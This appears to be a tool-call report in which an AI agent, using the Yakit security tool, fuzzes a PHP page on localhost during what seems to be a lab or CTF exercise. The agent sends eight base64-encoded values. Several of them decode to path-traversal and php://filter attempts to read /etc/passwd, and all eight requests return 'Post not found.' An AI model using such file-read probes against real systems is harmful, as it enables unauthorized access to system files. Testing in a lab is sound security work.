# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mpp6Zl3ovXCsZi8mmTTpN8WU8F
- **Identifier**: base64_precomputed

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 8
method: GET
query: {}
redirect-times: 3
regexp-match: (root:|attempt|not found|Kiddie)
runtime_id: 937c0eea-8c91-4953-8802-033d6a42835b
timeout: 10
url: http://127.0.0.1:32826/post.php?id={{params(p)}}
variables:
    p:
        - Li4vLi4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA==
        - Li9ldGMvcGFzc3dk
        - Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA==
        - cGhwOi8vZmlsdGVyL2NvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT0vZXRjL3Bhc3N3ZA==
        - U2NyaXB0S2lkZGllLXYyLg==
        - Li4v
        - Li4vLi4v
        - RXRlcm5hbEJsdWU=
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 22,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=Li4vLi4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA==",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "(root:|attempt|not found|Kiddie)",
      "regexp_match_count": 1,
      "regexp_matches": [
        "   5 | Content-Type: text/html; charset=UTF-8\r\n   6 | Content-Length: 22\r\n   7 | \r\n   8 \u003e \u003cp\u003ePost not found.\u003c/p\u003e\n                ^~~~~~~~~~   \n"
      ],
      "regexp_valid": true,
      "request": "GET /post.php?id=Li4vLi4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA== HTTP/1.1\r\nHost: 127.0.0.1:32826\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 218,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-697373996.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_received": true,
      "response_size": 196,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32826/post.php?id=Li4vLi4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA=="
    },
    {
      "artifact_error": null,
      "body_size": 22,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=Li9ldGMvcGFzc3dk",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "(root:|attempt|not found|Kiddie)",
      "regexp_match_count": 1,
      "regexp_matches": [
        "   5 | Content-Type: text/html; charset=UTF-8\r\n   6 | Content-Length: 22\r\n   7 | \r\n   8 \u003e \u003cp\u003ePost not found.\u003c/p\u003e\n                ^~~~~~~~~~   \n"
      ],
      "regexp_valid": true,
      "request": "GET /post.php?id=Li9ldGMvcGFzc3dk HTTP/1.1\r\nHost: 127.0.0.1:32826\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 198,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2605828215.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_received": true,
      "response_size": 196,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32826/post.php?id=Li9ldGMvcGFzc3dk"
    },
    {
      "artifact_error": null,
      "body_size": 22,
      "duration_ms": 15,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA==",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "(root:|attempt|not found|Kiddie)",
      "regexp_match_count": 1,
      "regexp_matches": [
        "   5 | Content-Type: text/html; charset=UTF-8\r\n   6 | Content-Length: 22\r\n   7 | \r\n   8 \u003e \u003cp\u003ePost not found.\u003c/p\u003e\n                ^~~~~~~~~~   \n"
      ],
      "regexp_valid": true,
      "request": "GET /post.php?id=Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA== HTTP/1.1\r\nHost: 127.0.0.1:32826\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 214,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-254236069.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_received": true,
      "response_size": 196,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32826/post.php?id=Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA=="
    },
    {
      "artifact_error": null,
      "body_size": 22,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=cGhwOi8vZmlsdGVyL2NvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT0vZXRjL3Bhc3N3ZA==",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "(root:|attempt|not found|Kiddie)",
      "regexp_match_count": 1,
      "regexp_matches": [
        "   5 | Content-Type: text/html; charset=UTF-8\r\n   6 | Content-Length: 22\r\n   7 | \r\n   8 \u003e \u003cp\u003ePost not found.\u003c/p\u003e\n                ^~~~~~~~~~   \n"
      ],
      "regexp_valid": true,
      "request": "GET /post.php?id=cGhwOi8vZmlsdGVyL2NvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT0vZXRjL3Bhc3N3ZA== HTTP/1.1\r\nHost: 127.0.0.1:32826\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 258,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-331341728.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_received": true,
      "response_size": 196,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32826/post.php?id=cGhwOi8vZmlsdGVyL2NvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT0vZXRjL3Bhc3N3ZA=="
    },
    {
      "artifact_error": null,
      "body_size": 22,
      "duration_ms": 23,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=U2NyaXB0S2lkZGllLXYyLg==",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "(root:|attempt|not found|Kiddie)",
      "regexp_match_count": 1,
      "regexp_matches": [
        "   5 | Content-Type: text/html; charset=UTF-8\r\n   6 | Content-Length: 22\r\n   7 | \r\n   8 \u003e \u003cp\u003ePost not found.\u003c/p\u003e\n                ^~~~~~~~~~   \n"
      ],
      "regexp_valid": true,
      "request": "GET /post.php?id=U2NyaXB0S2lkZGllLXYyLg== HTTP/1.1\r\nHost: 127.0.0.1:32826\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 206,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2339398035.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_received": true,
      "response_size": 196,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32826/post.php?id=U2NyaXB0S2lkZGllLXYyLg=="
    },
    {
      "artifact_error": null,
      "body_size": 22,
      "duration_ms": 10,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=Li4v",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "(root:|attempt|not found|Kiddie)",
      "regexp_match_count": 1,
      "regexp_matches": [
        "   5 | Content-Type: text/html; charset=UTF-8\r\n   6 | Content-Length: 22\r\n   7 | \r\n   8 \u003e \u003cp\u003ePost not found.\u003c/p\u003e\n                ^~~~~~~~~~   \n"
      ],
      "regexp_valid": true,
      "request": "GET /post.php?id=Li4v HTTP/1.1\r\nHost: 127.0.0.1:32826\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 186,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4125516593.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_received": true,
      "response_size": 196,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32826/post.php?id=Li4v"
    },
    {
      "artifact_error": null,
      "body_size": 22,
      "duration_ms": 12,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=Li4vLi4v",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "(root:|attempt|not found|Kiddie)",
      "regexp_match_count": 1,
      "regexp_matches": [
        "   5 | Content-Type: text/html; charset=UTF-8\r\n   6 | Content-Length: 22\r\n   7 | \r\n   8 \u003e \u003cp\u003ePost not found.\u003c/p\u003e\n                ^~~~~~~~~~   \n"
      ],
      "regexp_valid": true,
      "request": "GET /post.php?id=Li4vLi4v HTTP/1.1\r\nHost: 127.0.0.1:32826\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 190,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2892407882.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_received": true,
      "response_size": 196,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32826/post.php?id=Li4vLi4v"
    },
    {
      "artifact_error": null,
      "body_size": 22,
      "duration_ms": 9,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=RXRlcm5hbEJsdWU=",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "(root:|attempt|not found|Kiddie)",
      "regexp_match_count": 1,
      "regexp_matches": [
        "   5 | Content-Type: text/html; charset=UTF-8\r\n   6 | Content-Length: 22\r\n   7 | \r\n   8 \u003e \u003cp\u003ePost not found.\u003c/p\u003e\n                ^~~~~~~~~~   \n"
      ],
      "regexp_valid": true,
      "request": "GET /post.php?id=RXRlcm5hbEJsdWU= HTTP/1.1\r\nHost: 127.0.0.1:32826\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 198,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1466399552.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:46:31 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 22\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e",
      "response_received": true,
      "response_size": 196,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32826/post.php?id=RXRlcm5hbEJsdWU="
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1886937232.txt",
  "request_completed_count": 8,
  "request_count": 8,
  "request_sent_count": 8,
  "response_received_count": 8,
  "status_code_distribution": {
    "200": 8
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 8 requests, concurrent=5 ===
[info] [4/8] http://127.0.0.1:32826/post.php?id=cGhwOi8vZmlsdGVyL2NvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT0vZXRjL3Bhc3N3ZA== -> status=200, body=22 bytes, duration=6ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [2/8] http://127.0.0.1:32826/post.php?id=Li9ldGMvcGFzc3dk -> status=200, body=22 bytes, duration=11ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [3/8] http://127.0.0.1:32826/post.php?id=Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA== -> status=200, body=22 bytes, duration=15ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [1/8] http://127.0.0.1:32826/post.php?id=Li4vLi4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA== -> status=200, body=22 bytes, duration=20ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [5/8] http://127.0.0.1:32826/post.php?id=U2NyaXB0S2lkZGllLXYyLg== -> status=200, body=22 bytes, duration=23ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [6/8] http://127.0.0.1:32826/post.php?id=Li4v -> status=200, body=22 bytes, duration=10ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [8/8] http://127.0.0.1:32826/post.php?id=RXRlcm5hbEJsdWU= -> status=200, body=22 bytes, duration=9ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [7/8] http://127.0.0.1:32826/post.php?id=Li4vLi4v -> status=200, body=22 bytes, duration=12ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1886937232.txt
[info] === Batch Request Summary ===
Total: 8, Sent: 8, Responses: 8, Filtered: 0, Transport errors: 0
Status distribution: map[200:8]

--- Request #1 ---
URL: http://127.0.0.1:32826/post.php?id=Li4vLi4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA==
Path: /post.php?id=Li4vLi4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA==
HTTPS: false
Status: 200
Size: 22 bytes
Duration: 20ms
request #1 packet (preview):
GET /post.php?id=Li4vLi4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA== HTTP/1.1
Host: 127.0.0.1:32826
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-697373996.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:46:31 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
Regexp Match [(root:|attempt|not found|Kiddie)]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


--- Request #2 ---
URL: http://127.0.0.1:32826/post.php?id=Li9ldGMvcGFzc3dk
Path: /post.php?id=Li9ldGMvcGFzc3dk
HTTPS: false
Status: 200
Size: 22 bytes
Duration: 11ms
request #2 packet (preview):
GET /post.php?id=Li9ldGMvcGFzc3dk HTTP/1.1
Host: 127.0.0.1:32826
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2605828215.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:46:31 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
Regexp Match [(root:|attempt|not found|Kiddie)]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


--- Request #3 ---
URL: http://127.0.0.1:32826/post.php?id=Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA==
Path: /post.php?id=Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA==
HTTPS: false
Status: 200
Size: 22 bytes
Duration: 15ms
request #3 packet (preview):
GET /post.php?id=Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA== HTTP/1.1
Host: 127.0.0.1:32826
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-254236069.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:46:31 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
Regexp Match [(root:|attempt|not found|Kiddie)]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


--- Request #4 ---
URL: http://127.0.0.1:32826/post.php?id=cGhwOi8vZmlsdGVyL2NvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT0vZXRjL3Bhc3N3ZA==
Path: /post.php?id=cGhwOi8vZmlsdGVyL2NvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT0vZXRjL3Bhc3N3ZA==
HTTPS: false
Status: 200
Size: 22 bytes
Duration: 6ms
request #4 packet (preview):
GET /post.php?id=cGhwOi8vZmlsdGVyL2NvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT0vZXRjL3Bhc3N3ZA== HTTP/1.1
Host: 127.0.0.1:32826
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-331341728.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:46:31 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
Regexp Match [(root:|attempt|not found|Kiddie)]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


--- Request #5 ---
URL: http://127.0.0.1:32826/post.php?id=U2NyaXB0S2lkZGllLXYyLg==
Path: /post.php?id=U2NyaXB0S2lkZGllLXYyLg==
HTTPS: false
Status: 200
Size: 22 bytes
Duration: 23ms
request #5 packet (preview):
GET /post.php?id=U2NyaXB0S2lkZGllLXYyLg== HTTP/1.1
Host: 127.0.0.1:32826
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2339398035.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:46:31 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
Regexp Match [(root:|attempt|not found|Kiddie)]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


--- Request #6 ---
URL: http://127.0.0.1:32826/post.php?id=Li4v
Path: /post.php?id=Li4v
HTTPS: false
Status: 200
Size: 22 bytes
Duration: 10ms
request #6 packet (preview):
GET /post.php?id=Li4v HTTP/1.1
Host: 127.0.0.1:32826
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4125516593.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:46:31 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
Regexp Match [(root:|attempt|not found|Kiddie)]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


--- Request #7 ---
URL: http://127.0.0.1:32826/post.php?id=Li4vLi4v
Path: /post.php?id=Li4vLi4v
HTTPS: false
Status: 200
Size: 22 bytes
Duration: 12ms
request #7 packet (preview):
GET /post.php?id=Li4vLi4v HTTP/1.1
Host: 127.0.0.1:32826
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2892407882.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:46:31 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
Regexp Match [(root:|attempt|not found|Kiddie)]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


--- Request #8 ---
URL: http://127.0.0.1:32826/post.php?id=RXRlcm5hbEJsdWU=
Path: /post.php?id=RXRlcm5hbEJsdWU=
HTTPS: false
Status: 200
Size: 22 bytes
Duration: 9ms
request #8 packet (preview):
GET /post.php?id=RXRlcm5hbEJsdWU= HTTP/1.1
Host: 127.0.0.1:32826
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1466399552.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:46:31 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
Regexp Match [(root:|attempt|not found|Kiddie)]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /post.php?id=Li4vLi4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA== | 200 | 22 | 20ms | 
2 | /post.php?id=Li9ldGMvcGFzc3dk | 200 | 22 | 11ms | 
3 | /post.php?id=Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZA== | 200 | 22 | 15ms | 
4 | /post.php?id=cGhwOi8vZmlsdGVyL2NvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT0vZXRjL3Bhc3N3ZA== | 200 | 22 | 6ms | 
5 | /post.php?id=U2NyaXB0S2lkZGllLXYyLg== | 200 | 22 | 23ms | 
6 | /post.php?id=Li4v | 200 | 22 | 10ms | 
7 | /post.php?id=Li4vLi4v | 200 | 22 | 12ms | 
8 | /post.php?id=RXRlcm5hbEJsdWU= | 200 | 22 | 9ms | 

[info] multi-packet summary: requests=8, sent=8, responses=8, filtered=0, errors=0, status=map[200:8]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/29_session_20261201_937c0/task_react-http12700132826youve_discovere-3MpoRLEW/tool_calls/20_do_http_request_base64_precomputed/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/29_session_20261201_937c0/task_react-http12700132826youve_discovere-3MpoRLEW/tool_calls/20_do_http_request_base64_precomputed/result.json
``````````

## Artifact Files

